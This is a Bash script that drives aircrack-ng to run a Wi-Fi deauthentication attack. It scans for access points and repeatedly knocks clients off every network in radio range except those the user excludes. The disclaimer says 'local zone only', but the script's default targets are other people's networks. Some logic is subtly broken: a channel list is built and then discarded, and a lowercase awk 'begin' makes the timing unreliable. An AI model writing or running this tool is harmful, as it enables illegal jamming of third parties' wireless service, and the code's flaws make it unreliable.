#!/usr/bin/env bash
# linux-deauth.sh — local-zone deauthentication for Linux (Ubuntu/Debian), same idea as the macOS tool:
# knock clients off the access points in radio range, never touching excluded networks.
#
#   sudo tools/linux-deauth.sh --secs 30 --exclude-ssid YourNetwork
#
# Requires aircrack-ng (sudo apt install aircrack-ng). Untested-by-author — read before running.
# LOCAL ZONE ONLY: your own network must be excluded; jamming other people's networks is illegal.
set -euo pipefail

SECS=0
BAND=2
EXCLUDE_SSID=()
EXCLUDE_BSSID=()
DWELL=6
BURST=5
GAP_MS=3
REPEAT_S=2

usage() { echo "usage: sudo $0 [--secs S] [--band 2|5|all] [--chans 1,6,11] [--exclude-ssid NAME] [--exclude-bssid AA:BB:CC] [--dwell S] [--burst N] [--repeat S]" >&2; exit 2; }

while [[ $# -gt 0 ]]; do
    case "$1" in
        --secs) SECS=$2; shift 2 ;;
        --band) BAND=$2; shift 2 ;;
        --chans) IFS=',' read -ra CHANS <<< "$2"; shift 2 ;;
        --exclude-ssid) EXCLUDE_SSID+=("$2"); shift 2 ;;
        --exclude-bssid) EXCLUDE_BSSID+=("$2"); shift 2 ;;
        --dwell) DWELL=$2; shift 2 ;;
        --burst) BURST=$2; shift 2 ;;
        --repeat) REPEAT_S=$2; shift 2 ;;
        *) usage ;;
    esac
done

[[ $EUID -eq 0 ]] || { echo "run with sudo (needs monitor mode)" >&2; exit 1; }
command -v airodump-ng >/dev/null && command -v aireplay-ng >/dev/null || {
    echo "aircrack-ng not found: sudo apt install aircrack-ng" >&2; exit 1; }

# первый беспроводной интерфейс
WIFI=$(iw dev 2>/dev/null | awk '/Interface/ {print $2; exit}')
[[ -n "$WIFI" ]] || { echo "no wireless interface found" >&2; exit 1; }

echo "interface: $WIFI"
NM_RUNNING=$(systemctl is-active NetworkManager 2>/dev/null || true)
[[ "$NM_RUNNING" = active ]] && systemctl stop NetworkManager

restore() {
    airmon-ng stop "${MON:-}" >/dev/null 2>&1 || true
    ip link set "$WIFI" down 2>/dev/null || true
    iw dev "$WIFI" set type managed 2>/dev/null || true
    ip link set "$WIFI" up 2>/dev/null || true
    [[ "$NM_RUNNING" = active ]] && systemctl start NetworkManager
}
trap restore EXIT

MON=$(airmon-ng start "$WIFI" 2>/dev/null | awk '/monitor mode (enabled|already enabled) for/ {gsub("\\[","",$NF); gsub("]","",$NF); print $NF; exit}')
MON=${MON:-$WIFI}
echo "monitor interface: $MON"

# скан → CSV
CSV=$(mktemp /tmp/deauth-scan-XXXX.csv)
channel_args=()
if [[ -n "${CHANS+x}" ]]; then
    channel_args=()
    for c in "${CHANS[@]}"; do channel_args+=(--channel "$c"); done
    # airodump перебирает каналы сам, если не фиксировать — оставляем дефолт
    channel_args=()
fi
airodump-ng -w "$CSV" --output-format csv "${channel_args[@]}" --write-interval 1 "$MON" >/dev/null 2>&1 &
SCAN_PID=$!
sleep "$DWELL"
kill "$SCAN_PID" 2>/dev/null || true
wait "$SCAN_PID" 2>/dev/null || true

CSV_FILE=$(ls "$CSV"-*.csv 2>/dev/null | head -1)
[[ -n "$CSV_FILE" ]] || { echo "scan failed" >&2; exit 1; }

# парсим AP: BSSID, power, channel, ssid
declare -a TARGETS=()
while IFS=, read -r bssid power _ beacon inter lan auth cipher _ ch ssid _; do
    bssid=$(echo "$bssid" | xargs); ssid=$(echo "$ssid" | xargs); ch=$(echo "$ch" | xargs)
    [[ "$bssid" =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]] || continue
    skip=0
    for e in "${EXCLUDE_SSID[@]:-}"; do [[ "$ssid" == "$e" ]] && skip=1; done
    for e in "${EXCLUDE_BSSID[@]:-}"; do [[ "${bssid^^}" == "${e^^}"* ]] && skip=1; done
    (( skip )) && { echo "excluded: $ssid ($bssid)"; continue; }
    if [[ "$BAND" = "2" ]]; then [[ "$ch" =~ ^[0-9]+$ ]] && (( ch <= 13 )) || continue; fi
    if [[ "$BAND" = "5" ]]; then [[ "$ch" =~ ^[0-9]+$ ]] && (( ch >= 36 )) || continue; fi
    TARGETS+=("$bssid")
done < "$CSV_FILE"
rm -f "$CSV"-*

if [[ ${#TARGETS[@]} -eq 0 ]]; then echo "no targets found (all excluded or scan too short — try --dwell 10)"; exit 0; fi
echo "targets: ${TARGETS[*]}"

DEADLINE=$(( $(date +%s) + SECS ))
sent=0
while [[ $SECS -eq 0 || $(date +%s) -lt $DEADLINE ]]; do
    for bssid in "${TARGETS[@]}"; do
        aireplay-ng -0 "$BURST" -a "$bssid" --ignore-negative-one "$MON" >/dev/null 2>&1 || true
        sent=$((sent + BURST))
        sleep "$(awk "begin{s=$GAP_MS/1000; print s}")"
    done
    echo "sent $sent frames total"
    sleep "$REPEAT_S"
done
echo "done: $sent deauthentication frames"
